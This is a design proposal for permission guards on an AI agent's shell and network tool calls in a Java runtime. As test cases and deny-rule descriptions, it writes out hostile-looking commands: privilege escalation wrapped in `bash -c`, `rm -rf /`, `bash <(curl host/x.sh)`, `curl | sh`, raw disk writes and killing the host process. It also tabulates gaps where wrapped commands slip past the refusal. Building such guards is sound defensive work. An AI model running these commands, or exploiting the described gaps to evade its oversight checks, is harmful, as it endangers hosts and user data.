---
title: "Tool call guards: four guards beyond the permission policy"
author: fujilie
id: D_20261226_tool-call-guards
type: D
modules:
  - harness-permissions
  - agentserver
status: proposal
issue: 167
---

# Tool call guards: four guards beyond the permission policy

> Source · openJiuwen contributors, [agent-runtime-java @ 31567753](https://gitcode.com/fujilie/agent-runtime-java/tree/31567753), GitCode, 2026 (code repository). The reference implementation is `agent_shield.tool_permission` of [agent-security @ 4db199b](https://gitcode.com/openJiuwen/agent-security/tree/4db199b), GitCode, 2026 (code repository), a dependency of `jiuwenswarm` since its commit `ca18564bb`. Decision source: the gap analysis `java-security-gap-analysis.md` of 2026-12-24, which is not under version control; its P1 entry "engine-attached guards not migrated" is the problem this note answers. Batch 1 is implemented in two layers and awaits review: the hard refusal stays in the rail and holds when the policy is off; the forms that hide a command from a static read are a component of the engine and act only while the policy is on, as in the reference. Batch 2 and the component list are implemented and await review; batches 3 and 4 are not implemented. Of the eleven components the reference engine registers, Java has three, has one more through the second layer of batch 1, has one in part, plans two in this note, has code for one that the runtime does not reach, and has no counterpart for three; the table under "The eleven components" lists them. The reference also carries seventeen built-in rules where Java carries ten; the seven missing rules are listed under "Built-in rules". The guards that exist today are specified in [Permission rail decisions](../../specs/harness_permissions/S_02_permission-rail-decisions.md) and, for the engine, in [Permission checks and effective rules](https://gitcode.com/openJiuwen/agent-core-java/blob/develop/.agents/agent-docs/specs/harness/S_08_security-engine.md) of agent-core-java.

## Problem and existing behavior

The permission rail decides a tool call from the policy layers and refuses four groups of shell commands outright. Both read the command as the model wrote it. A command that carries another command inside it — a shell started with `-c`, a substitution, an encoded PowerShell payload — is judged by its outer text, and the inner command is never examined.

### What exists today

| Check | Where | What it does | How it reads the command |
| --- | --- | --- | --- |
| Policy layers | [`PermissionLayers`](../../../../service/agent-service-server/src/main/java/com/openjiuwen/service/server/agent/PermissionLayers.java), composed per call | Allow, ask or deny per tool and per shell rule | The outer text |
| Hard refusal | [`CommandRiskClassifier.prohibitedReason`](../../../../service/agent-service-adapters/agent-service-adapters-agentcore/src/main/java/com/openjiuwen/service/adapters/agentcore/harness/tools/CommandRiskClassifier.java), reached through `CommandGuard` | Refuses privilege escalation, system package management and global installs, system service and mount control, `rm --no-preserve-root` and a fork bomb | The outer text, and every command nested in it |
| Risk categories | `CommandRiskClassifier.classify` | Raises an allowed call to ask when it installs dependencies, reaches the network, runs a script or writes outside the workspace | The outer text |
| File guard | [`FileGuardChecker`](https://gitcode.com/openJiuwen/agent-core-java/blob/develop/core/src/main/java/com/openjiuwen/harness/security/FileGuardChecker.java) of agent-core-java | Checks the paths a command reads or writes | Paths the command names |
| Obfuscated commands | [`AgentGuardRules.COMMAND_OBFUSCATION_PATTERNS`](https://gitcode.com/openJiuwen/agent-core-java/blob/develop/core/src/main/java/com/openjiuwen/harness/rails/security/AgentGuardRules.java), 20 patterns | Flags `base64 -d \| sh`, `curl \| sh`, `-EncodedCommand` and a substitution that wraps a dangerous command | The outer text |

### The smallest failing scenario

The rail refuses `sudo apt-get install x`. It does not refuse the same command wrapped in a shell. The patterns of the hard refusal match a command name only at the start of the text or after a separator, and inside a quoted string neither holds. Measured on 2026-12-26 with the patterns copied from `CommandRiskClassifier`:

| Command as sent by the model | Refused |
| --- | --- |
| `sudo apt-get install x` | Yes |
| `bash -c "sudo apt-get install x"` | No |
| `bash -c 'systemctl stop nginx'` | No |
| `bash -c "rm -rf / --no-preserve-root"` | No |
| `sh -c "rm -rf /"` | No |

The last row is not a gap of wrapping: the pattern requires `--no-preserve-root` or a bare `/`, and `rm -rf /` in a quoted string is not refused by the direct form either. It is listed because the reference implementation refuses it through a different route, the delete counter of batch 2.

Two more facts bound the problem. The hard refusal is the only check that still runs when the policy is disabled, so in the full-access profile it is the whole of the command defence. And the reference implementation guards four things the Java harness does not guard at all: a network destination, a batch deletion, the host process and a command the static checks cannot see into.

### The eleven components

The reference engine registers eleven components, in this order. Each row names what Java has for it today.

| Component | What it does | Java today |
| --- | --- | --- |
| `InjectionComponent` | Refuses shell syntax that hides a command from static inspection: backticks, `$()`, process substitution, and the PowerShell `Invoke-Expression`, encoded command, `&` call and `[ScriptBlock]::Create` | Reached, while the policy is on. `CommandStructureGuard` of the adapter is a component of the engine and carries the same patterns as the reference; see the measured table after this one. For the POSIX group, backticks, `$()` and process substitution, agent-core-java has the same rules in `BashSecurity.checkInjection`, but that method is called only by `BashTool` of agent-core-java, and the `bash` tool the model reaches is the one of the adapter; see the paragraph after this table |
| `CommandAllowlistComponent` | Checks the first word of a command against an allowlist. The reference enables an allowlist of 31 commands by default and switches it off only when configured to `null` | The code exists and is not reached. `BashTool` of agent-core-java has `checkCommandAllowlist`, with the same `shell_allowlist` setting; an empty allowlist lets every command through, and `SysOperationRail` registers `BashTool` without one. It is called only from that `BashTool`, which the `bash` call of the model does not reach |
| `DestructiveWarningComponent` | Attaches a warning to a matching shell call without deciding the permission | No counterpart |
| `HighRiskCommandComponent` | Marks a command that matches a configured pattern as high risk, which asks. Off by default | In part: `CommandRiskClassifier` of the adapter labels a command, and the rail raises an allowed call to ask when a label is present. Its patterns are fixed in code |
| `TieredPolicyComponent` | Judges approvals, built-in rules, user rules, tool baselines and defaults in order | Present as the `TieredPolicy` class, not as a component |
| `HostGuardComponent` | Refuses a command that would stop the host process | Implemented as `HostGuard` in agent-core-java, asked while the policy is on; batch 4 |
| `FileGuardComponent` | Path policy for file reads and writes | Present as `FileGuardChecker`, now asked as a component |
| `DeletionGuardComponent` | Asks when one call removes at least the threshold of entries | Implemented in batch 2, awaiting review |
| `ImmutableControlPlaneComponent` | Refuses writes to the control-plane files of the host, independently of `file_guard.enabled` | No counterpart |
| `NetGuardComponent` | Address rules and a connection policy for network tools | Not ported as designed on 2026-12-29; the inner-address check that `fetch_webpage` already runs is kept and three addresses are added to it (batch 3, not yet implemented) |
| `UndeterminedShellGuardComponent` | Returns "undetermined" and requires a manual approval when the file accesses of a shell command cannot be judged statically. Off by default | No counterpart. `TieredPolicy.shellAstFloor` asks for a command that cannot be parsed, which is close in effect but does not judge file accesses |

The first row needs a word. `InjectionComponent` and the first layer of batch 1 are easy to confuse and are not the same check. The first layer refuses a hard-refused command that is wrapped in another command, such as `bash -c "sudo ..."`, by asking whether the inner command is one of the refused ones; it is asked from the rail before the policy is read and holds when the policy is off. `CommandStructureGuard`, the second layer, refuses a command that contains a form static inspection cannot read, such as `echo $(cat secret)`, whatever the inner command is; it is a component of the engine and acts only while the policy is on, as `InjectionComponent` does in the reference. Neither stands in for the other.

**Why `BashSecurity.checkInjection` does not act on the runtime.** Two tools are named `bash`. `CommandToolProvider` of the adapter registers `harness.command.bash`, which runs through `ManagedCommandRuntime`. `SysOperationRail` of agent-core-java registers `BashTool` of agent-core-java, which calls `BashSecurity.checkInjection` before it runs a command. Both reach the resource manager under different ids. `DeepAgent` registers the configured tools before it sets up the rails (`DeepAgent.java`, lines 929 and 933), and `AbilityManager.addToolCard` (`AbilityManager.java`, lines 1731 to 1744) returns `duplicate_tool` for a second card of the same name, so the card of the adapter stays and the card of agent-core-java is dropped. A call is dispatched by name: the card is taken from the name map, and the instance is then taken by the id of that card (`AbilityManager.java`, lines 978 and 1309 to 1317). The `bash` call of the model therefore reaches the adapter's tool. Measured on an `AbilityManager` on 2026-12-28: adding the adapter's card returned `added_tool`, adding the card of `BashTool` returned `duplicate_tool`, and the card found by name was the adapter's. The registration was not measured on a whole agent.

Measured on 2026-12-29 after the split into two layers. The second column asks `CommandGuard.prohibitedReason` of the adapter, the first layer, which holds when the policy is off. The third asks `CommandStructureGuard.evaluate`, the second layer, which the engine asks only while the policy is on. The fourth goes through the permission rail with the built-in policy on. Every row is held by a test of `CommandGuardTest`, `CommandStructureGuardTest` or `HarnessPermissionRailTest`.

| Command | First layer, `CommandGuard` | Second layer, `CommandStructureGuard` | The permission rail, policy on |
| --- | --- | --- | --- |
| `` echo `echo hi` `` | Allowed | Refused, "backtick command substitution" | Refused |
| `echo $(echo hi)` | Allowed | Refused, "$() command substitution" | Refused |
| `cat <(echo hi)` | Allowed | Refused, "process substitution <() or >()" | Refused |
| `echo plain` | Allowed | Allowed | Allowed, by the built-in rule `shell_allow_echo` |
| `iex (Get-Content x)` | Allowed | Refused, "Invoke-Expression is disabled" | Refused |
| `grep iex .` | Allowed | Allowed | Asks. Neither guard refuses it; the approval comes from the built-in rule `shell_obfuscated_or_dynamic_execution` of agent-core-java, see below |
| `git commit -m "mentioning iex in a message"` | Allowed | Allowed | Asks, for the same reason as the row above |
| `powershell -c "iex (Get-Content x)"` | Allowed | Refused, "Invoke-Expression is disabled"; the injection component of the reference does not refuse it | Refused |
| `bash -c "sudo id"` | Refused, "privilege escalation commands are disabled" | The engine is not asked; the first layer has refused | Refused |
| `bash -c "sudo id`, quote left open | Allowed | Refused, "unreadable_wrapping" | Refused |
| `& "./script.ps1"` | Allowed | Allowed, as in the reference | Asks, by the tool baseline |
| `& $script` | Allowed | Refused, "the PowerShell call operator & is disabled" | Refused |

With the policy off every row but `bash -c "sudo id"` is let through; `anUnreadableWrappedCommandIsLetThroughWhileThePolicyIsOff` and `aShellFormThatHidesACommandIsLetThroughWhileThePolicyIsOff` of `HarnessPermissionRailTest` hold this. `ManagedCommandRuntime` asks the first layer alone before it starts a process, so a caller that reaches it without the rail is not refused for an unreadable command; `commandThatCannotBeReadIsNotRefusedByTheRuntime` of `CommandToolProviderTest` holds this.

The committed revision of batch 1 matched `Invoke-Expression` as a word anywhere in the command, so `grep iex .` and a `git commit` whose message carries `iex` were refused, and the refusal held when the policy was disabled. The reference avoids this by anchoring its cross-dialect rules to the command position, the start of the line or after `;`, a line break, `\|` or `&`. The match was narrowed to the command position on 2026-12-28, and the forms moved into `CommandStructureGuard` on 2026-12-29. The guard matches the word in command position only, and in addition refuses it inside a script handed to a PowerShell entry point, which the injection component of the reference leaves to its structure component and built-in rules; Java has no structure component. The `&` call operator is matched as the reference matches it: refused when followed by an expression in parentheses or a variable, allowed when followed by a quoted script path or a script block.

**A defect of the same kind in the built-in rules of agent-core-java, outside this change.** The pattern of the built-in rule `shell_obfuscated_or_dynamic_execution` of agent-core-java contains `(\b(iex|Invoke-Expression)\b)`, which matches the word anywhere. After the two guards let `grep iex .` through, the command still asks for an approval under the built-in policy, and this rule is why. Changing it means changing `builtin_rules.yaml` of agent-core-java for every caller of `PermissionEngine`, so it is not made with this split and is recorded as the thirteenth open question in the Chinese design.

### Built-in rules

The built-in rules are one layer of the tiered policy. `TieredPolicy` loads them from a resource inside the package; they are not the `rules` of the configuration. The reference carries seventeen and Java carries ten. "Strict" below means a `permission_mode` of `strict`.

| Rule | What it matches | Level | Decision | Java |
| --- | --- | --- | --- | --- |
| `shell_fs_recursive_or_forced_delete` | A recursive, forced or batch delete on a critical path: the root, a wildcard, the home directory, the working directory or its parent | CRITICAL | Deny when strict, otherwise ask | Present |
| `shell_ps_recursive_or_forced_delete` | A removal with `Remove-Item`, `ri`, `erase`, `rmdir` or `del` and a recursive or force option | HIGH | Ask | **Missing** |
| `shell_registry_delete` | `reg delete`, or a removal under a registry drive such as `HKLM:` or `HKCU:` | CRITICAL | Deny when strict, otherwise ask | **Missing** |
| `shell_disk_partition_or_raw_device_write` | Formatting, partitioning or writing a block device directly, such as `mkfs`, `fdisk`, `dd of=/dev/sda` | CRITICAL | Deny when strict, otherwise ask | Present |
| `shell_download_and_execute` | A download handed straight to a shell, such as `curl ... \| bash` or `iwr ... \| iex` | CRITICAL | Deny when strict, otherwise ask | Present |
| `shell_obfuscated_or_dynamic_execution` | An encoded payload that is decoded and run, `eval`, `iex`, or an inline interpreter run | CRITICAL | Deny when strict, otherwise ask | Present |
| `shell_reverse_shell_or_bind_shell` | A reverse shell, a bind shell, or an interpreter that opens a network channel to run commands | CRITICAL | Deny when strict, otherwise ask | Present |
| `shell_privilege_escalation` | `sudo`, `su`, `doas`, `pkexec`, `runas` and other ways to raise a privilege | CRITICAL | Deny when strict, otherwise ask | Present |
| `shell_data_exfiltration` | Sending a local file or a command output out with `curl`, `wget`, `scp`, `rsync`, `ftp` or `nc` | CRITICAL | Deny when strict, otherwise ask | Present |
| `shell_remote_execution_or_lateral_movement` | A remote session, a remote process creation, a lateral move | CRITICAL | Deny when strict, otherwise ask | Present |
| `shell_fork_bomb_or_resource_abuse` | A fork bomb, lifting a process limit, or stopping many critical processes | CRITICAL | Deny when strict, otherwise ask | Present |
| `shell_system_shutdown_or_reboot` | A shutdown, a reboot, a change to the shutdown or reboot run level | CRITICAL | Deny when strict, otherwise ask | Present |
| `shell_chmod_world_writable` | A `chmod` that makes a file or a directory writable by every user | HIGH | Ask | **Missing** |
| `shell_ld_preload_hijack` | Setting `LD_PRELOAD` or `DYLD_INSERT_LIBRARIES` so that a process loads a chosen library | HIGH | Ask | **Missing** |
| `shell_clear_audit_history` | Clearing the shell history or an audit trail: `history -c`, removing a `*_history` file, turning off the PowerShell history save | HIGH | Ask | **Missing** |
| `shell_disable_firewall` | Turning off or emptying a firewall: `ufw disable`, `iptables -F`, `Set-NetFirewallProfile -Enabled False` | HIGH | Ask | **Missing** |
| `shell_docker_privileged` | Starting a container with `--privileged`, `--cap-add SYS_ADMIN` or `--pid host` | HIGH | Ask | **Missing** |

The seven missing rules share no theme. Three of them, and part of a fourth, match Windows commands. None of their ids appears in a resource directory of agent-core-java or agent-runtime-java. Whether to add them is open question 8. For the ten rules present on both sides, what they match is described alike; the regular expressions were not compared word for word.

### What stays outside this change

- The policy layers, the four approval actions and the thirteen configuration RPCs; they are decided in [Permission policy of the AgentServer](../active/D_20261224_agentserver-permission-policy.md) and implemented.
- `AgentGuardRail`, which inspects what the model is asked to do and what it writes; it is wired and runs in `enforce` by default.
- The file guard of agent-core-java, including its control-plane and download handling that the reference implementation added after December 14.
- The runtime policy, the sandbox projection, the meta-tool expansion and the undetermined-shell guard of `agent_shield.tool_permission`. They are not guards in the sense of this note and no gap is claimed for them.
- The removal of the hard refusal from the adapter, or its move into agent-core-java. The fourth open question records why it is deferred.
- A branch that switches the command path from the sandbox configuration. The command runtime and the two command guards of the runtime are the protection in use while an external sandbox is not enabled. This note adds one decision on the sandbox configuration: while a sandbox service is connected the adapter does not register its own command tools, so the `bash` name is left to `BashTool` of agent-core-java. It does not connect a sandbox; the mode of `SysOperation` stays with whoever connects it. Decided question 11 records this.

## Options and choice

### O1. Where a guard decision is made

| Candidate | Caller-visible effect | Compatibility and operational cost | Evidence |
| --- | --- | --- | --- |
| Keep every check in the rail, as today | The rail grows one branch per guard | The rail in the adapter owns security judgements that do not depend on the host; an embedder that builds its own rail loses them | [Permission rail decisions](../../specs/harness_permissions/S_02_permission-rail-decisions.md) |
| A list of guard components inside `PermissionEngine`, each asked and the strictest answer kept | The guards apply wherever the engine is used, including outside AgentServer; they do not run when the policy is disabled or the checks are inactive | The engine has no component list today; the file guard and the external-directory check are called directly. The list is a new seam and the two existing checks should become components of it | Reference `PermissionEngine._evaluate`, which asks every component and merges the strictest |
| Guards as separate rails, like `AgentGuardRail` | Each guard interrupts or rejects on its own | Several rails would each raise an approval for one call, and the order of rails would decide which one the user sees | `HarnessAgentFactory.defaultRails` orders eight rails |

Selected: the second for the guards that read a policy. A guard that answers the same question the engine answers — may this call run — reaches every caller that asks the engine. The cost is that `PermissionEngine` changes its shape; the two existing checks move behind the same seam so that one list is the whole decision.

The command guard of batch 1 is the exception and stays in the rail, for a reason read from `PermissionEngine.checkPermission`: when `enabled` is `false`, or when `permissionChecksActive` says the checks are inactive, the method returns `ALLOW` before any component is asked. The hard refusal must hold in the full-access profile, where the policy is disabled, so a guard made of hard refusals cannot live behind that early return. Its cost is the one the first option names: an embedder that builds its own rail does not get it.

The reference implementation votes per candidate command, not per call: a compound command is split and each part judged, and the strictest part decides. Java evaluates the outer command once. This design keeps the Java behaviour for batches 2 to 4 and changes it only where a batch says so.

### O2. Which revision of the reference implementation to follow

| Candidate | Effect | Cost | Evidence |
| --- | --- | --- | --- |
| The revision `jiuwenswarm` pins, `e6a70fb` of 2026-12-14 | Java matches what the product runs today | Misses the two guard fixes kept after the pin: a deletion count that fails closed, and the removal of a host guard rule that refused every `bash` call | `pyproject.toml` of `jiuwenswarm`, line 89 |
| The current `develop`, `4db199b` of 2026-12-26 | Java includes the two guard fixes | Java and the product differ until the pin moves | `git log e6a70fb..4db199b -- agent_shield/tool_permission`: 19 files, +1484 and −265 lines across the whole package; of the commits that touch the four guards, two are kept fixes and one addition of the tool guard (`e0594f7`) was reverted whole (`4e240ee`) |

Selected: the current `develop`. The differences that matter to this design are the fail-closed deletion count and the removal of `hostguard/shell_mismatch.py`, an unconditional block of `bash` calls that was a defect. A Java port of the pinned revision would reintroduce both.

### O3. How a wrapped command is examined

| Candidate | Effect | Cost | Evidence |
| --- | --- | --- | --- |
| Ask for every command that contains a substitution or a nested shell | No wrapped command runs without an approval | Most shell commands a developer agent writes use `$(...)` or a pipe; the user would approve nearly everything and learn to approve without reading | Reference `InjectionComponent`, first rule |
| Refuse the inner command when it matches a hard refusal, and ask when the inner command cannot be read | The hard refusal holds under wrapping; unreadable commands ask | Needs the inner command extracted; the existing `ShellAst` of agent-core-java splits on operators but does not parse a quoted string | `ShellStructureFlags.hasCommandSubstitution` |
| Do nothing | The behaviour of the table above stays | None | — |

Selected: the first, in two layers, decided on 2026-12-29. The first layer refuses the inner command when it matches a hard refusal; it is asked from the rail before the policy is read and holds when the policy is off, because its refusals are anchored to the command position and name commands that cannot succeed in the sandbox. The second layer refuses the forms that hide a command from a static read, and an unreadable command; it is a component of the engine and acts only while the policy is on, as `InjectionComponent` does in the reference, which does not count it among its always-on components. The cost is the one named for the second candidate: the inner command has to be extracted, and the existing `ShellAst` of agent-core-java does not parse a quoted string.

### O4. What the host guard protects

| Candidate | Effect | Cost | Evidence |
| --- | --- | --- | --- |
| Copy the reference rules | Blocks `pkill jiuwenswarm` and the like | The names are the Python process names; on Java they match nothing, so the guard would be a list of rules that never fire | `hostguard/safety.py`, `_BASE_DANGEROUS_COMMAND_PATTERNS` |
| Protect the process the guard runs in, by its own process identity | Blocks a kill of the AgentServer whatever it is called | Needs the process identity at run time and a portable way to read the target of a kill | `_runtime_process_ids` of the reference |
| No host guard on Java | Nothing blocks a kill of the AgentServer | An agent that runs `pkill -f java` ends its own host | — |

Selected: the second. The guard compares the target of a kill command with the process identity of the AgentServer and of the processes it knows it owns, and refuses when they meet. A kill by image name, such as `taskkill /IM java.exe` or `pkill -f java`, is refused when the AgentServer itself runs under that image. The names of the reference rules are not ported.

### O5. Whether the guards are on by default

| Guard | Reference default | Selected default | Reason |
| --- | --- | --- | --- |
| Command, batch 1 | The injection component is always asked | On | The hard refusal is on today; the batch makes it hold |
| Batch deletion, batch 2 | Active only when soft delete is enabled | On, with the reference threshold of 100 | Soft delete is a host feature the Java instance does not have; without the counter a batch deletion in the workspace asks nothing |
| Network destination, batch 3 | Off | Off | The reference defaults to off. The Java harness registers `fetch_webpage`, which the guard would inspect, so the guard has a tool to act on; it stays off until an operator turns it on because its default connection policy also refuses loopback, which a local deployment may rely on |
| Host process, batch 4 | On | On | The guard protects availability and has no approval to annoy the user with |

## State and ownership

The four batches are independent. Each one names its modules, its decision, its limits and the check that would show it wrong. A later batch does not depend on an earlier one, and the order is the order of value, not of dependency.

### Batch 1. The hard refusal holds under wrapping; the forms that hide a command are refused while the policy is on

**Modules.** agent-runtime-java `agent-service-adapters-agentcore`, package `harness.tools`, next to `CommandRiskClassifier`: `CommandGuard` for the first layer and `CommandStructureGuard` for the second. The rail overrides `buildComponents` of `PermissionEngine` to add the second layer to the components, as it does for `DeletionCountGuard`. agent-core-java is not changed by this batch.

**Decision.** Batch 1 is in two layers that share one scanner.

The first layer, `CommandGuard`, extracts the commands nested in a shell call and hands each one, and the outer command, to the hard refusal. It is asked at two places: by the rail before the policy, where `prohibitedReason` was called, so the refusal keeps running when the policy is disabled; and by `ManagedCommandRuntime` before it starts a process, so a caller that reaches the runtime without the rail is refused as well. The guard takes the hard refusal as a parameter, so it does not name the classifier and can move into agent-core-java without change when the refusal moves with it.

The second layer, `CommandStructureGuard`, is a component of `PermissionEngine`. It refuses three groups of forms, each at `DENY`: the POSIX substitutions, backticks, `$()` and process substitution, with the patterns of the reference unchanged; the PowerShell forms that hide a command, `Invoke-Expression` in command position and inside a script handed to a PowerShell entry point, the `&` call operator followed by an expression or a variable, `[scriptblock]::Create`, and a PowerShell payload routed through a bash entry point; and a command whose wrapping cannot be read. The engine asks it only while the policy is on, which is what the reference does: `InjectionComponent` is not among the always-on components of the reference engine, so with the policy off the forms are let through there as well.

The first layer sits in the adapter rather than in agent-core-java because of the early return described under O1, not because the dependency could not be built: the adapter depends on agent-core at `0.1.19`, the same version the local agent-core-java builds, so a local install of that build replaces the published artifact and the wiring could be verified in either module. The extraction covers the four forms the reference injection rules name:

| Form | Example | What is extracted |
| --- | --- | --- |
| A shell started with `-c` | `bash -c "sudo id"` | `sudo id` |
| A command substitution | `echo $(sudo id)`, `` echo `sudo id` `` | `sudo id` |
| A process substitution | `bash <(curl host/x.sh)` | `curl host/x.sh` |
| An encoded PowerShell payload | `powershell -EncodedCommand <base64>`, and the abbreviation `-enc` | The decoded script, when it decodes as UTF-16LE |

A command that uses one of these forms and cannot be extracted — an unbalanced quote, a substitution the extractor does not recognise, a payload that does not decode — is not refused by the first layer: the outer command is still handed to the hard refusal, and the unreadable form itself is refused by the second layer, so only while the policy is on. The reference handles such a command in its structure component, which returns "undetermined" and asks, and is off by default; Java refuses.

The extraction is bounded: at most eight levels of nesting and at most 64 nested commands per call. A command beyond either bound is refused as unreadable by the second layer.

Beyond the wrapping, `AgentGuardRules.COMMAND_OBFUSCATION_PATTERNS` already covers `base64 -d | sh` and `curl | sh`. This batch does not duplicate those patterns.

**Why two layers.** The refusal of the first layer is anchored to the command position and names commands that cannot succeed in the sandbox and have no legitimate use, so a harmless command is rarely refused, and the refusal is right to hold when the policy is off. The refusal of the second layer rests on "a static check cannot tell what this will run", not on the command being harmful; `git commit -m "$(cat msg)"` is ordinary use in a development task, and the reference lets these forms through when its policy is off. Treating them as hard refusals would refuse more than the reference does at exactly the point where the user has turned the policy off.

**Limits.** A nested command is extracted by a scanner of quotes and parentheses written for this guard, not by a parse tree and not by `ShellAst` of agent-core-java, which splits on operators and does not read a quoted string. A payload built at run time — a variable that holds a command, a file that is sourced — cannot be extracted by any static check; the pipeline rule of `AgentGuardRules` covers the common form, and the rest is outside this batch. A command run from inside a script — `bash x.sh`, `curl host/x.sh \| bash`, `eval` — is outside this batch too. An encoded payload is decoded and scanned, never run.

**With an external sandbox.** The two layers do not depend on where the command runs, but one of the two places that ask the first layer does. `SysOperationRail` of agent-core-java, which `HarnessAgentFactory` registers unconditionally, hands the tools it registers — `bash`, and the file tools — a sandbox target: the sandbox of the current skill, or the `SysOperation` the rail holds when its mode is `SANDBOX`. With a target, `BashTool` runs the command through the sandbox and returns a failure when the sandbox shell is unavailable; it does not fall back to the host. Without one, it starts the process on the host. Because tools of the same name keep the one registered first, `harness.command.bash` would stay the `bash` the model reaches for as long as the adapter registers it. So the adapter stops registering its command tools when `externalSandboxEnabled` is set in `HarnessOptions`: `HarnessAgentFactory.build` then leaves the command runtime out of the tool context, `CommandToolProvider` returns no tool, and `bash`, `process_status` and `process_stop` are left out, whether a runtime or a runtime factory was offered. `EquippedAgentFactory` borrows no runtime from `CommandRuntimeRegistry` while the switch is on, and `AgentServerConfiguration` reads `openjiuwen.service.external.sandbox.enabled` into it. The switch does not connect a sandbox. A sandbox deployment therefore has two conditions: the `SysOperation` is in `SANDBOX` mode, which whoever connects the sandbox sets, and the switch is on, which this note provides. Once both hold, `ManagedCommandRuntime` is not reached and the first layer is asked by the rail alone; the rail asks by tool name, so it is not affected. The second layer and batches 2 to 4 sit on the engine and are not affected either. The sandbox limits what a command can reach; the guards decide whether it runs. They add up and neither replaces the other, so the guards stay in force under a sandbox.

**What would show this wrong.** `bash -c "ls"` asks or refuses; `echo "text (in parentheses)"` is refused, although parentheses that are not a substitution are not a form; with the policy on, `git commit -m "fix: $(whoami) typo"` is refused, where before this batch it ran, and with the policy off it runs.

### Batch 2. A batch deletion asks

**Modules.** agent-core-java `core`, package `com.openjiuwen.harness.security`: the guard and the `PermissionComponent` list the engine asks. The rail overrides `buildComponents` of the engine to add the guard; it passes no new constructor argument, so an embedder that builds the engine itself is not made to change.

**Decision.** A new `DeletionCountGuard` counts the entries one shell call would remove. The count reaches the threshold — 100 by default, read from `soft_delete.batch_delete_threshold` of the `permissions` section, `0` disables the counter — and the call asks. The counter is on even when `soft_delete.enabled` is not `true`, which differs from the reference on purpose: the reference ties the counter to its soft-delete feature, and the Java instance has no soft delete, so tying it would leave the counter off in every installation.

The count is an estimate made without touching the target:

| Target | How it is counted |
| --- | --- |
| A path without a wildcard | One entry, plus every entry of the directory it names. A directory is counted in full whether or not the command names a recursive option, as the reference counts it: a removal without that option fails on a directory that is not empty, so counting its direct children alone would understate what the call can remove |
| A path with a wildcard | The entries the pattern matches in its parent directory |
| `find … -delete` | The entries the expression of `find` matches, for the predicates the guard understands |

A count that cannot be completed — a directory that cannot be read, a `find` expression the guard does not understand, a path that holds an unexpanded variable, a path that resolves outside the workspace root and cannot be inspected — asks, with the reason that the range could not be determined. This is the fail-closed behaviour the reference implementation adopted on 2026-12-23.

**Limits.** The count is of file-system entries, not of what the user would call a file; a `node_modules` directory counts by its entries. A deletion the guard does not recognise as a deletion — a script that calls `unlink`, a `git clean` — is not counted.

**What would show this wrong.** `rm -rf build` in a workspace with a `build` directory of 150 entries asks, where today it runs under the default policy.

### Batch 3. A network destination is refused

**Modules.** agent-core-java `core`, the `UrlUtils` class only; no change in agent-runtime-java.

**Decision (revised on 2026-12-29).** The reference `NetGuardComponent` is not ported. `fetch_webpage` is the only tool in the Java harness whose destination the model chooses, and it already refuses inner addresses before every fetch and again after every redirect. The batch keeps that check and adds to it the three addresses the reference refuses and Java does not. No component is added to the permission engine and no configuration key is introduced.

**Why the guard adds little on Java.** The model can reach the network through four paths, and each is already covered or is not the guard's business:

| Path | Who chooses the destination | Today | Gap |
| --- | --- | --- | --- |
| `fetch_webpage` | The model, through `url` | Refuses private, loopback and metadata addresses before every fetch and after every redirect; on by default | Three addresses, see below |
| `free_search` | Fixed: the endpoint of the search provider, from an environment variable | The tool takes a `query` only | None |
| `paid_search` | Fixed: the endpoint of the search provider | The tool takes a `query` only | None |
| `curl` or `wget` inside `bash` | The model, through the command text | `CommandRiskClassifier` marks the call as network access, and the rail turns an allow into an approval that shows the whole command while the policy is on (`HarnessPermissionRail.java`, lines 347 to 352); nothing stops it while the policy is off | No application-layer check in full-access mode |

MCP servers and remote A2A agents take their addresses from the deployment, not from the model, and are not in the table.

The capabilities the reference has over Java, and what each is worth on Java:

| Capability of the reference | Worth on Java | Why |
| --- | --- | --- |
| Connection policy: refuse plain HTTP, loopback and private addresses | None | It applies to the `network_connect` tool only (`component.py`, lines 242 to 246), and Java has no such tool |
| Decide on a DNS snapshot, so that the answer cannot change between the check and the connection | Low | `fetch_webpage` judges the resolved address and checks again after a redirect; the window inside one fetch is small |
| Allow and deny rules by host name | Low | One tool takes a destination from the model and it already refuses by address class; host name rules are mostly an allow list, and there is no configuration entry for one |
| A refusal that enters the approval record | Low | The check returns an error to the model and raises no approval, so there is no approval to record |
| Three special-purpose addresses | Low, and cheap | A few lines in `UrlUtils`, see below |

**The addresses to add (not yet implemented).** Compared with the address classes of the reference (`address_policy.py`), `UrlUtils.isInnerIpAddress` and its IPv6 branch lack three:

| Address | What it is | Java today |
| --- | --- | --- |
| `168.63.129.16` | Azure WireServer, the management endpoint inside a virtual machine | In none of the refused ranges; allowed |
| `fd00:ec2::254` | IPv6 address of the Alibaba Cloud metadata service | Inside `fc00::/7`: the test is that the first byte AND `0xFE` equals `0xFC`, which `0xFD` satisfies, so it is already refused; listed so that the result does not depend on the range test |
| `100.100.100.200` | IPv4 address of the Alibaba Cloud metadata service | Inside `100.64.0.0/10`, so already refused; listed for the same reason |

Only `168.63.129.16` is allowed today. Two more ranges the reference refuses, `192.88.99.0/24` and `203.0.113.0/24`, are a deprecated relay range and a documentation range; neither serves metadata, and neither is added. The host name rule `metadata.google.internal` is not added either: the name resolves into `169.254.0.0/16`, which the check refuses once the name is resolved.

**What the existing check covers.** `fetch_webpage` calls `UrlUtils.checkUrlIsValid` before every fetch ([`WebTools`](https://gitcode.com/openJiuwen/agent-core-java/blob/develop/core/src/main/java/com/openjiuwen/harness/tools/WebTools.java), line 806), which resolves the host name and refuses any address that `isInnerIpAddress` names: `0.0.0.0/8`, `10.0.0.0/8`, `127.0.0.0/8`, `100.64.0.0/10`, `169.254.0.0/16`, `172.16.0.0/12`, `192.168.0.0/16`, `192.0.0.0/24`, `198.18.0.0/15` and `224.0.0.0/3` for IPv4, and loopback, link-local, site-local, multicast and `fc00::/7` for IPv6. The check runs inside the tool at execution time, so it holds whether the policy is on or off; for that reason it stays in the tool and is not moved into the permission engine, where a component is asked only while the policy is on.

**Operating condition.** The environment variable `SSRF_PROTECT_ENABLED` must not be set to `false`. While it is unset the check is on; the value `false`, in any case, turns the whole check off, and nothing is logged when it does.

**Enterprise and local deployments.** An enterprise instance runs inside a network policy, where a host firewall or the network can refuse outbound traffic. A network-layer refusal covers every outbound connection, including one that `curl` makes from `bash` while the policy is off, so it covers more than a check that reads a tool argument. A local deployment has no such layer; there the inner-address check of `fetch_webpage` is the only application-layer line, which is why the operating condition above matters more there.

